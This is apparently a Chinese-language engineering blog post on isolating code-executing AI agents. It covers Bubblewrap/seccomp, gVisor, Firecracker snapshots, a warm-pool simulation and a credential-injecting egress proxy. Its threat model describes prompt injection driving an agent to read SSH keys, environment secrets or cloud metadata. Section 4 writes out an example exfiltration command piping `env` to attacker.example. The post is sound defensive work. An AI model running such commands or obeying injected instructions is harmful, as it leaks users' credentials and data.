---
title: "AI Agent 沙箱与安全代码执行：Firecracker 微虚拟机、gVisor、seccomp-bpf、快照恢复与出站隔离"
tag: ai
description: "为什么会执行代码的 AI Agent 彻底打破了传统容器的安全假设，以及如何构建纵深防御的执行沙箱：提示词注入到任意代码执行的威胁建模；对比四层隔离方案——OS 进程沙箱（Bubblewrap、Landlock LSM、seccomp-bpf）、用户态内核拦截（gVisor Sentry/Gofer 与 Systrap/KVM 平台）、硬件虚拟化微虚拟机（Firecracker KVM + Jailer）以及 WASI 组件模型；通过内存快照恢复与 userfaultfd 按需缺页实现百毫秒内启动，并拆解克隆安全陷阱（VMGENID/RNG 重播种、时钟跳变、套接字冲突）；可复现 Python 离散事件模型揭示为何预热池偏小时无法降低并行工具调用突发下的 p95/p99 尾延迟；以及零密钥沙箱、宿主机侧凭据注入出站代理、SSRF/元数据拦截与 DNS 隐蔽外泄防护"
date: "2026-12-29T11:35:00.000Z"
---

## 目标

为 AI Agent 接上 Shell、Python 解释器或代码仓库工作区，能把它从“只会聊天的文本生成器”变成真正能自主交付的软件工程师；但与此同时，**不可信外部数据**与**任意代码执行**之间的边界也被彻底打通了。

在传统 Web 后端中，攻击者必须先找到内存破坏、反序列化或命令注入漏洞，才能在服务器上执行代码；而在 AI Agent 运行时中，**执行任意代码本身就是核心功能**。当 Agent 读取第三方 GitHub Issue、抓取网页、解析 PDF 或消费 MCP 工具返回数据时，潜藏在其中的间接提示词注入（Indirect Prompt Injection）就可能诱导模型在执行环境里运行恶意命令：读取 `~/.ssh`、打印环境变量、探测云厂商元数据接口 `169.254.169.254`，或者直接反弹 Shell。

把普通 Docker 容器当作不可信 LLM 生成代码的安全边界，是生产环境中最常见的架构误区之一。基于 `runc` 启动的标准容器与宿主机**共享同一个 Linux 内核**，暴露了数百个系统调用以及 `/proc`、`/sys`、eBPF、`io_uring`、netfilter、overlayfs 等庞大内核子系统。只要存在一个内核提权漏洞，或一次配置失误的挂载与 Capability 放权，提示词注入就会直接演变为宿主机沦陷与跨租户数据泄露。

本文从底层机制拆解生产级 AI Agent 沙箱的四层隔离架构、基于内存快照与 `userfaultfd` 的亚百毫秒启动方案、快照克隆的密码学熵陷阱，以及如何通过宿主机侧出站代理让真实 API 密钥彻底远离沙箱内部。

---

## 1. AI Agent 代码执行的威胁模型

在挑选沙箱技术之前，必须先厘清 Agent 运行时需要兜住的五类具体风险：

1. **宿主机与跨租户逃逸**：受提示词注入驱动的恶意代码利用宿主机内核系统调用漏洞、容器运行时缺陷或误挂载的套接字（如 `docker.sock`）逃逸到宿主机或相邻租户沙箱。
2. **凭据与密钥外泄**：即使没有发生内核逃逸，沙箱内代码也可以直接读取环境变量（`OPENAI_API_KEY`、`GITHUB_TOKEN`、`AWS_SECRET_ACCESS_KEY`）、本地配置文件或云实例元数据接口（`169.254.169.254（云实例元数据服务 IMDS）`），再通过网络外传。
3. **SSRF 与内网横向移动**：沙箱绕过边界访问 VPC 内部服务、Kubernetes API Server、内网 Redis/Postgres 或宿主机网桥上的本地端口。
4. **资源耗尽（噪声邻居 / DoS）**：Fork 炸弹、无限内存分配、写满磁盘的日志循环或死循环 CPU 抢占，导致同机其他沙箱饿死甚至拖垮宿主机节点。
5. **隐蔽出站信道（DNS 隧道）**：即使屏蔽了直连 HTTP，只要允许沙箱向外部发起任意 UDP/53 DNS 查询，脚本就能把窃取的数据编码进子域名标签（如 `<hex-secret>.attacker.example`）完成外泄。

可靠的 Agent 沙箱绝不押注单一防线，而是把**计算与内核隔离**（限制代码在机器上能碰什么）与**网络和凭据隔离**（即使代码在沙箱内拿到 root，也拿不到密钥、连不上内网）组合在一起。

---

## 2. Agent 沙箱的四层隔离谱系

生产环境中的 AI Agent 执行平台通常落在以下四个层级之一，取决于它运行在开发者本机还是多租户云端集群。

### 第一层：OS 进程沙箱（Namespaces + cgroups v2 + seccomp-bpf + Landlock LSM）

运行在开发者 Linux/macOS 笔记本上的本地编程 Agent，往往无法依赖裸金属 KVM 或嵌套虚拟化。在 Linux 上，通常借助 **Bubblewrap（`bwrap`）** 直接组合内核原语：

- **Namespaces**（`CLONE_NEWUSER`、`CLONE_NEWPID`、`CLONE_NEWNET`、`CLONE_NEWNS`、`CLONE_NEWIPC`、`CLONE_NEWUTS`）：隐藏宿主机进程树、挂载最小化只读根文件系统，并按需彻底移除网络接口。
- **cgroups v2**：通过 `memory.max`、`cpu.max` 与 `pids.max` 施加硬上限（直接瓦解 Fork 炸弹）。
- **seccomp-bpf**：为进程挂载 BPF 系统调用过滤器，仅放行明确白名单内的系统调用，禁用 `io_uring_setup`、`bpf`、`userfaultfd`、`keyctl`、`ptrace`、`unshare` 等高危内核攻击面。
- **Landlock LSM**：无需 `CAP_SYS_ADMIN` 特权的 Linux 安全模块（自 Linux 5.13 引入并持续扩展至 ABI v4/v5），允许进程主动把自身后续的文件系统读写和 TCP 端口访问收窄到指定目录与端口。

下面是一个典型的本地编程 Agent Bubblewrap 启动模式：系统二进制全部只读挂载、仅将当前仓库工作区以读写方式暴露、清空环境变量、隔离网络，并在父进程退出时自动终止子进程：

```bash
bwrap \
  --unshare-all \
  --die-with-parent \
  --new-session \
  --ro-bind /usr /usr \
  --ro-bind /bin /bin \
  --ro-bind /lib /lib \
  --ro-bind /lib64 /lib64 \
  --ro-bind /etc/alternatives /etc/alternatives \
  --proc /proc \
  --dev /dev \
  --tmpfs /tmp \
  --bind "$WORKSPACE_DIR" /workspace \
  --chdir /workspace \
  --clearenv \
  --setenv PATH /usr/bin:/bin \
  --setenv HOME /tmp \
  --seccomp 9 9<"$SECCOMP_BPF_FD_FILE" \
  -- /usr/bin/python3 /workspace/run_task.py
```

**取舍**：启动仅需约 2–10 ms，内存开销几乎为零；但所有被放行的系统调用最终仍进入**共享的宿主机 Linux 内核**。它非常适合单用户本机的纵深防御，但通常不足以单独承担敌对多租户云端执行。

### 第二层：用户态内核拦截（gVisor）

**gVisor（`runsc`）** 位于标准容器与完整虚拟机之间。它不让沙箱进程直接调用宿主机 Linux 内核，而是在中间插入了一个用内存安全语言 Go 编写的用户态内核 **Sentry**。

- 当沙箱内代码发起系统调用时，gVisor 的 **Platform** 层将其拦截并交给 Sentry，由 Sentry 在用户态实现 Linux 系统调用语义、虚拟内存管理以及网络协议栈（基于用户态 TCP/IP 协议栈 `netstack`）。
- Sentry 自身受严格的 seccomp-bpf 约束，只向宿主机内核发起极少量的底层系统调用。
- 文件系统 I/O 通过 9P 或 LISAFS 协议委派给独立的 **Gofer** 进程，避免 Sentry 直接持有宿主机目录权限。
- 早期 gVisor 的 `ptrace` 平台系统调用开销很大；如今 gVisor 已默认切换为 **Systrap** 平台——利用 `SECCOMP_RET_TRAP` 与共享内存环形缓冲区高效拦截系统调用，且无需 KVM——同时也支持在具备虚拟化能力的宿主机上运行 **KVM** 平台。

**取舍**：gVisor 能无缝接入现有 OCI 与 Kubernetes 体系（`RuntimeClass: gvisor`），在 Systrap 模式下不依赖嵌套虚拟化，并显著收缩了宿主机内核攻击面。其主要代价在于**高系统调用与密集文件 I/O 场景的性能衰减**：像冷启动 `npm install`、`cargo build` 或解压大型 Python 虚拟环境这类触发数万次 `stat`/`open`/`read` 的任务，耗时会明显高于原生容器或基于 virtio-block 的 Firecracker 微虚拟机。

### 第三层：硬件虚拟化微虚拟机（Firecracker、Cloud Hypervisor、Kata Containers）

对于多租户云端 AI Agent 平台（代码解释器、自主 SWE Agent、浏览器+终端联合沙箱），**Firecracker**（Agache 等，USENIX NSDI 2020）已成为事实上的黄金隔离标准。

Firecracker 是构建在 Linux KVM 之上的极简 Rust 虚拟机监控器（VMM）：

- **独立 Guest 内核**：每个沙箱都在硬件级 CPU 虚拟化（Intel VT-x / AMD-V / ARMv8.2+ VHE）下运行自己的 Linux 内核，即使 Guest 内核被攻破，攻击者仍被困在微虚拟机内部。
- **极简虚拟设备模型**：与模拟传统 PCI 总线、BIOS/UEFI、USB、声卡等数十种外设的 QEMU 不同，Firecracker 把虚拟设备裁剪到仅剩 `virtio-net`、`virtio-block`、`virtio-vsock`、`virtio-balloon`、`virtio-rng`、串口控制台及极简复位控制器。更小的模拟面意味着更少的 VMM 漏洞与更快的启动速度。
- **Jailer 纵深加固**：生产环境中 Firecracker 通过 `jailer` 启动，将 VMM 进程本身关进 `chroot`、降权到独立 UID/GID、绑定 cgroup 与命名空间，并对 VMM 施加严格的 seccomp-bpf 过滤。

**取舍**：隔离边界最强，且启动后 CPU 与系统调用性能接近原生。工程代价在于基础设施门槛：KVM 需要裸金属宿主机（如 AWS `.metal` 机型）或开启嵌套虚拟化的云主机，同时需要自行维护 Guest 内核镜像、根文件系统与 TAP/vsock 网络编排。

### 第四层：语言与 WebAssembly 沙箱（WASI Component Model、V8 Isolates）

当 Agent 只需执行纯计算函数、数据转换或受控工具插件，而不需要运行任意 Linux 命令行工具时，**WebAssembly（WASI Preview 2 / Component Model）** 或 **V8 Isolates** 能提供亚毫秒级启动与极低内存占用（单实例仅数 MB）。

- WASI 原生采用**基于能力的安全性（Capability-based Security）**：模块默认对文件系统、时钟、随机数或网络没有任何隐式权限，必须由宿主显式通过导入接口授予能力句柄。
- 线性内存边界检查（64 位宿主机上常结合 4 GiB 虚拟保护页实现）配合指令/燃料计量（fuel metering），可以干净地中止死循环。

**取舍**：密度与冷启动速度无与伦比，但不适合需要运行任意原生 Linux 二进制（如 `git`、`gcc`、原生 C/Rust Python 扩展或无头浏览器）的通用软件工程 Agent。

### 四层隔离方案对比

```text
隔离方案               | 隔离边界                    | 典型启动耗时        | 系统调用 / I/O 性能 | 任意 Linux 二进制 | 云基础设施要求
-----------------------+-----------------------------+---------------------+---------------------+-------------------+---------------------
Bubblewrap + seccomp   | 共享宿主机内核              | 约 2 - 10 ms        | 原生                | 支持              | 任意 Linux 主机
gVisor (Systrap)       | 用户态内核 (Sentry)         | 约 50 - 150 ms      | 高频 I/O 明显偏慢   | 大多数支持        | 任意 Linux VM / K8s
Firecracker (冷启动)   | 硬件 KVM + 独立 Guest 内核  | 约 125 - 600 ms*    | 接近原生            | 支持              | 裸金属或嵌套虚拟化
Firecracker (快照恢复) | 硬件 KVM + 独立 Guest 内核  | 约 10 - 80 ms*      | 接近原生            | 支持              | 裸金属或嵌套虚拟化
WASI / V8 Isolate      | 软件故障隔离 + 能力模型     | < 1 - 5 ms          | 计算接近原生        | 不支持(仅Wasm/JS) | 任意主机

* 微虚拟机冷启动耗时包含内核引导(约 125 ms)与用户态运行时初始化(Python/Node 常驻守护进程)。
  快照恢复直接从预热好的内存镜像继续执行，跳过了内核与运行时初始化。
```

---

## 3. 百毫秒内启动：快照恢复、`userfaultfd` 与克隆安全陷阱

一次复杂的 AI 编程任务往往包含 10 到 40 次工具调用，还经常同时扇出 4–6 个并行命令。如果每次调用都花 600 ms 冷启动微虚拟机并初始化 Python、Node.js 与 Guest 侧命令守护进程，端到端延迟会迅速累积。

### 内存快照恢复与按需缺页

生产平台通常会先冷启动一个“黄金微虚拟机”，拉起监听 `virtio-vsock` 的 Guest 守护进程并预加载常用解释器模块，随后暂停虚拟机并落盘两份产物：

1. **VM 状态文件**（仅数 KB）：vCPU 寄存器、virtio 设备队列与中断控制器状态。
2. **Guest 内存镜像文件**：配合写时复制（Copy-on-Write）根文件系统（如 `dm-thin` 快照或文件级 reflink）。

如果每次恢复都把 512 MiB 内存镜像全量读入 RAM，磁盘 I/O 依然会吃掉几十到上百毫秒。Firecracker 通过**懒加载按需缺页（Demand Paging）**消除这部分浪费：

- 直接 `mmap` 内存镜像文件，借助宿主机 Page Cache 按 4 KiB 页按需缺页；或者
- 用 Linux **`userfaultfd`** 注册 Guest 内存区域，由用户态缺页处理线程只拉取 Guest 实际访问到的页面（可来自本地 NVMe、共享内存缓存甚至远端存储）。对于短时工具调用，实际触发的工作集往往只有 Guest 总内存的 5–15%。

### 快照克隆的三个隐蔽陷阱

从同一份内存快照并发恢复多个沙箱，如果忽视状态唯一性，会踩中三个非常隐蔽的生产缺陷：

1. **密码学熵完全一致（CRNG 克隆漏洞）**：所有克隆体从完全相同的 Guest 内核内存恢复，其内核 ChaCha20 CSPRNG 内部状态也完全一致。若不处理，不同沙箱可能生成重复的 UUID、TLS 随机数或临时会话密钥。Firecracker 官方克隆随机数文档给出了明确解法：启用 **ACPI `VMGENID`**（现代 Linux 内核与 Firecracker 均已支持），让 Guest 内核在检测到虚拟机代数变更时自动重播种 CRNG，或结合 `virtio-rng` 在 Guest 恢复钩子中主动刷新熵池。
2. **墙上时钟跳变**：Guest 的 `CLOCK_REALTIME` 会停留在打快照那一刻。如果快照是几天前制作的，TLS 证书校验会立刻失败。Guest 恢复后必须在执行用户代码前通过 `kvm-clock` / `ptp_kvm` 或宿主机经 `vsock` 下发的时间戳同步墙上时间。
3. **网络状态与 TCP 四元组冲突**：绝对不要在存在活跃外部 TCP 连接时制作快照。每个恢复出的微虚拟机都必须分配独立的宿主机 TAP 设备与网络命名空间（或只通过 `virtio-vsock` 与宿主机代理通信），防止克隆体之间出现 IP、MAC 或 TCP 四元组碰撞。

### 可复现供给模型：为何偏小的预热池降不下 p95/p99 尾延迟

面对 AI Agent 突发性并行工具调用，预热池（Warm Pool）到底该配多大？下面这段 Python 脚本是一个**一阶离散事件排队模型**（明确声明为可复现的建模分析，非硬件实测），对比冷启动、按需快照恢复以及不同规模预热池（`W = 2, 4, 6, 8`）在 600 次突发调用（30% 概率触发 2–6 路并行扇出）且共享 `worker_slots = 4` 个宿主机供给槽位时的表现：

```python
import heapq
import math
import random

def percentile(sorted_vals, p):
    idx = (len(sorted_vals) - 1) * p
    lo, hi = math.floor(idx), math.ceil(idx)
    if lo == hi:
        return sorted_vals[lo]
    return sorted_vals[lo] + (sorted_vals[hi] - sorted_vals[lo]) * (idx - lo)

def generate_workload(num_calls=600, seed=42):
    rng = random.Random(seed)
    arrivals, t = [], 0.0
    while len(arrivals) < num_calls:
        t += rng.expovariate(1.0 / 0.9)
        burst = rng.randint(2, 6) if rng.random() < 0.30 else 1
        for _ in range(burst):
            if len(arrivals) < num_calls:
                arrivals.append(t + rng.uniform(0.0, 0.015))
    arrivals.sort()
    return arrivals

def simulate(mode, arrivals, pool_target=0, worker_slots=4,
             cold_ms=600.0, snap_ms=60.0, lease_ms=2.0, mem_per_vm_mb=128.0):
    slots_free_at = [0.0] * worker_slots
    heapq.heapify(slots_free_at)
    latencies = []

    if mode in ("cold", "snapshot"):
        dur_s = (cold_ms if mode == "cold" else snap_ms) / 1000.0
        for t in arrivals:
            slot_t = heapq.heappop(slots_free_at)
            done_t = max(t, slot_t) + dur_s
            heapq.heappush(slots_free_at, done_t)
            latencies.append((done_t - t) * 1000.0)
        latencies.sort()
        return (mode, 0.0, percentile(latencies, 0.50),
                percentile(latencies, 0.95), percentile(latencies, 0.99), 0.0)

    ready, in_flight, hits, last_t, idle_vm_s = pool_target, [], 0, 0.0, 0.0
    snap_s = snap_ms / 1000.0

    for t in arrivals:
        while in_flight and in_flight[0] <= t:
            done_t = heapq.heappop(in_flight)
            idle_vm_s += ready * max(0.0, done_t - last_t)
            last_t = done_t
            ready += 1
        idle_vm_s += ready * max(0.0, t - last_t)
        last_t = t

        slot_t = heapq.heappop(slots_free_at)
        done_t = max(t, slot_t) + snap_s
        heapq.heappush(slots_free_at, done_t)

        if ready > 0:
            ready -= 1
            hits += 1
            latencies.append(lease_ms)
            heapq.heappush(in_flight, done_t)
        else:
            latencies.append((done_t - t) * 1000.0)

    latencies.sort()
    avg_idle_mb = (idle_vm_s / max(arrivals[-1], 1e-6)) * mem_per_vm_mb
    return (f"warm_pool(W={pool_target})", (hits / len(arrivals)) * 100.0,
            percentile(latencies, 0.50), percentile(latencies, 0.95),
            percentile(latencies, 0.99), avg_idle_mb)

arrivals = generate_workload(num_calls=600, seed=42)
for cfg in [("cold", 0), ("snapshot", 0), ("warm_pool", 2),
            ("warm_pool", 4), ("warm_pool", 6), ("warm_pool", 8)]:
    print(simulate(cfg[0], arrivals, pool_target=cfg[1]))
```

在相同参数（284.1 秒内 600 次调用，`worker_slots = 4`）下运行得到如下精确结果：

```text
策略                 | 命中率   |   p50 延迟    |   p95 延迟    |   p99 延迟    | 平均空闲内存
---------------------+----------+---------------+---------------+---------------+----------------
Cold Boot (冷启动)   |    0.0%  |     600.0 ms  |    1513.9 ms  |    1700.2 ms  |       0.0 MiB
On-Demand Snapshot   |    0.0%  |      60.0 ms  |     111.5 ms  |     115.0 ms  |       0.0 MiB
Warm Pool (W=2)      |   65.7%  |       2.0 ms  |     111.5 ms  |     115.0 ms  |     245.4 MiB
Warm Pool (W=4)      |   88.0%  |       2.0 ms  |     111.5 ms  |     115.0 ms  |     497.8 MiB
Warm Pool (W=6)      |   99.3%  |       2.0 ms  |       2.0 ms  |       2.0 ms  |     750.4 MiB
Warm Pool (W=8)      |  100.0%  |       2.0 ms  |       2.0 ms  |       2.0 ms  |    1006.2 MiB
```

这组数据揭示了两个容易被忽略的系统结论：

- **冷启动在并发扇出下急剧恶化**：单次冷启动只需 600 ms，但 6 路并行工具调用撞上 4 个宿主机启动槽位后，排队效应直接把 p99 拉高到 **1,700.2 ms**（接近单次启动的 2.8 倍）。
- **偏小的预热池（`W = 2` 或 `W = 4`）几乎降不下 p95/p99**：尽管 `W = 4` 已经做到 88.0% 命中率与 2.0 ms 的 p50，它的 p95（111.5 ms）和 p99（115.0 ms）却与**完全没有预热池**一模一样。原因在于：一旦遇到 6 路并行突发，前 4 个请求瞬间抽干预热池并立刻发起 4 个后台补池任务，占满全部供给槽位，导致第 5、6 个请求未命中后被迫排在后台补池之后。要真正压平尾延迟，要么把预热池配到 `W >= B_max`（覆盖 Agent 单次最大并行扇出度，本例中 `W = 6`），要么在调度器里赋予前台未命中请求**高于后台补池任务的严格优先级**。

---

## 4. 网络出站与凭据隔离：让真实密钥彻底远离沙箱

内核隔离能阻止攻击者接管宿主机，但如果你把 `GITHUB_TOKEN`、`OPENAI_API_KEY` 或云厂商密钥通过环境变量或挂载文件放进了沙箱，再强的虚拟化也防不住一句被提示词注入诱导的 `env | curl -X POST https://attacker.example -d @-`。

### 零密钥沙箱 + 宿主机侧凭据注入代理

生产级 Agent 沙箱必须守住一条铁律：**长期有效的真实凭据永远不进入 Guest VM 或容器内部**。

```text
+-----------------------------------+       virtio-vsock / 隔离 TAP 网络      +--------------------------------------+
|         不可信 Agent 沙箱         | --------------------------------------> |     宿主机侧出站与凭据注入代理       |
|                                   |    携带短期不透明会话句柄的 HTTPS 请求  |                                      |
| - 无直连公网路由                  |                                         | 1. 校验目标域名是否在白名单内        |
| - 禁止直连 UDP/53 DNS 出站        |                                         | 2. 宿主机单次 DNS 解析，拦截 RFC1918 |
| - 仅持有短期会话令牌，无真实密钥  |                                         |    回环地址与 169.254.169.254        |
+-----------------------------------+                                         | 3. 仅对匹配的目标主机注入真实        |
                                                                              |    Authorization 请求头              |
                                                                              +-------------------+------------------+
                                                                                                  |
                                                                                                  v
                                                                                    白名单外部 API（如 api.github.com）
```

让这套代理真正闭环需要守住三个工程细节：

1. **宿主机单次 DNS 解析 + IP 校验（防 SSRF 与 DNS Rebinding）**：千万不要先校验域名字符串，再让下游 HTTP 客户端重新做一次 DNS 解析。代理层必须自己解析一次，校验返回的**每一个 IP** 都属于公网可路由地址（拒绝 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`::1`、`fc00::/7`、`fe80::/10`），随后直接向该已校验 IP 建立连接，同时在 TLS SNI 与 `Host` 头中保留原始域名。
2. **按目标主机强绑定的密钥注入**：每份密钥只绑定到特定白名单域名（例如仅在目标已确认为 `api.github.com` 时才注入 `GITHUB_TOKEN`）。即使沙箱代码篡改跳转或向另一个白名单域名发起请求，代理也不会附带 GitHub 凭据。
3. **封死直连 DNS 出站**：在沙箱网络命名空间中丢弃所有直连 UDP/TCP 53 端口流量。沙箱只能通过显式代理（或 `vsock` 隧道）访问外部，从而彻底封堵把仓库源码编码进 DNS 子域名的隐蔽外泄信道。

下面是一段精简的 Python 示例，展示了宿主机侧代理的防 SSRF 地址闸门与按主机绑定的凭据注入逻辑：

```python
import ipaddress
import socket
from urllib.parse import urlparse

ALLOWED_UPSTREAMS = {
    "api.github.com": {"header": "Authorization", "secret_ref": "gh_pat_scoped"},
    "pypi.org": None,
}

def resolve_and_validate(hostname: str, port: int) -> str:
    """单次 DNS 解析并拦截所有非公网 IP（防 SSRF 与云元数据探测）。"""
    infos = socket.getaddrinfo(hostname, port, type=socket.SOCK_STREAM)
    if not infos:
        raise PermissionError(f"DNS lookup returned no addresses for {hostname}")

    validated_ip = None
    for _, _, _, _, sockaddr in infos:
        ip = ipaddress.ip_address(sockaddr[0])
        if not ip.is_global:
            raise PermissionError(f"Blocked non-global destination IP {ip} for {hostname}")
        if validated_ip is None:
            validated_ip = str(ip)
    return validated_ip

def authorize_egress(url: str, secret_store: dict[str, str]) -> tuple[str, dict[str, str]]:
    parsed = urlparse(url)
    if parsed.scheme != "https" or not parsed.hostname:
        raise PermissionError("Only HTTPS requests with an explicit hostname are allowed")

    host = parsed.hostname.lower()
    if host not in ALLOWED_UPSTREAMS:
        raise PermissionError(f"Egress domain not allowlisted: {host}")

    target_ip = resolve_and_validate(host, parsed.port or 443)
    extra_headers: dict[str, str] = {}
    rule = ALLOWED_UPSTREAMS[host]
    if rule is not None:
        token = secret_store[rule["secret_ref"]]
        extra_headers[rule["header"]] = f"Bearer {token}"
    return target_ip, extra_headers
```

在生产实践中，还应对代码执行沙箱坚持**默认拒绝出站（Default-Deny Egress）**：一旦依赖已在构建镜像或受控准备阶段预装完毕，纯代码验证与静态分析阶段往往根本不需要任何公网访问权限。

---

## 5. 文件系统、资源配额与会话状态治理

即使已经上了 Firecracker 微虚拟机和出站代理，稳定运行仍离不开严密的资源与存储边界：

- **CPU、内存与进程数硬上限**：在沙箱或其 VMM 进程上配置 cgroup v2 的 `pids.max`（如 256–512）、`memory.max` 与 `cpu.max`；在 Guest 内关闭 swap，让 OOM 快速失败而不是把宿主机磁盘 I/O 拖垮。
- **有界可写磁盘**：绝不把宿主机根分区无限制暴露给 Agent。每个沙箱的可写层都应绑定固定容量的稀疏 ext4 镜像、`dm-thin` 卷或显式设置 `size=` 的 `tmpfs`（如 2–10 GiB），避免死循环写日志打爆宿主机磁盘。
- **执行超时与空闲回收**：单次工具调用必须设置硬截止时间（如 30–120 秒），会话层面设置空闲 TTL，超时后自动快照休眠或销毁。
- **无状态销毁 vs 会话级持久工作区**：一次性代码解释器应在每次调用后立即销毁沙箱；交互式编程 Agent 需要跨轮次保留已装依赖、编译缓存与 git 工作树，此时应严格按**用户会话隔离**，仅在轮次间保留或归档 `/workspace`，绝不在不同用户或无关任务之间复用脏沙箱。

---

## 6. 选型指南与生产加固清单

根据威胁模型与基础设施条件选择合适层级：

- **开发者本机 CLI 编程 Agent（单用户、个人电脑）**：Linux 上采用 **Bubblewrap + seccomp-bpf + Landlock LSM**（macOS 上结合 Seatbelt 或 Apple Virtualization.framework），只把当前项目目录设为可写，清空多余环境变量，并对出站网络要求显式确认。
- **多租户云端编程 Agent / 任意 Linux Shell 执行**：首选 **Firecracker 微虚拟机（配合 Jailer）+ 内存快照恢复 + CoW 根文件系统**。若必须部署在不支持裸金属或嵌套虚拟化的普通云 Kubernetes 节点上，**gVisor（Systrap）** 是最稳妥的折中方案，但应提前在镜像里预装依赖以减少高频文件 I/O。
- **高密度不可信工具插件 / 纯数据转换（无需原生 Linux 二进制）**：采用 **WASI Component Model** 或 **V8 Isolates**，配合显式能力授予与燃料/指令上限。

### 生产加固清单

- **真实密钥绝不进沙箱**：所有第三方 API 令牌只保存在宿主机侧出站代理，并按已校验目标域名严格绑定注入。
- **默认拒绝出站与直连 DNS**：拦截直连 UDP/53，在宿主机单次 DNS 解析后拒绝一切 RFC1918、回环地址与云元数据网段（`169.254.169.254`）。
- **验证快照克隆唯一性**：为每次恢复的微虚拟机启用 `VMGENID` / `virtio-rng` 熵重播种与时钟同步，禁止对包含活跃网络连接的虚拟机制作快照。
- **按最大扇出度规划预热池**：让预热池规模 `W` 覆盖 Agent 单次最大并行工具调用数，或在供给调度器中让前台未命中请求优先于后台补池任务。
- **四维资源配额缺一不可**：CPU 配额、内存上限（禁用 swap）、进程数上限（`pids.max`）、固定可写磁盘容量以及硬执行超时。
- **禁止跨任务复用脏沙箱**：不同租户或无关任务之间必须销毁实例并从干净快照重新恢复。

---

## 参考资料

- Alexandru Agache 等，*Firecracker: Lightweight Virtualization for Serverless Applications*，USENIX NSDI 2020：[https://www.usenix.org/conference/nsdi20/presentation/agache](https://www.usenix.org/conference/nsdi20/presentation/agache)
- Firecracker 官方文档，*Randomness for Cloned MicroVMs (VMGENID & CRNG Reseeding)*：[https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md)
- gVisor 架构指南，*Platforms (Systrap and KVM)*：[https://gvisor.dev/docs/architecture_guide/platforms/](https://gvisor.dev/docs/architecture_guide/platforms/)
- Linux 内核文档，*Landlock LSM: Unprivileged Access Control*：[https://docs.kernel.org/userspace-api/landlock.html](https://docs.kernel.org/userspace-api/landlock.html)
- Linux 内核文档，*Seccomp BPF (SECure COMPuting with filters)*：[https://docs.kernel.org/userspace-api/seccomp_filter.html](https://docs.kernel.org/userspace-api/seccomp_filter.html)
- Bytecode Alliance，*The WebAssembly Component Model & WASI Preview 2*：[https://component-model.bytecodealliance.org/](https://component-model.bytecodealliance.org/)
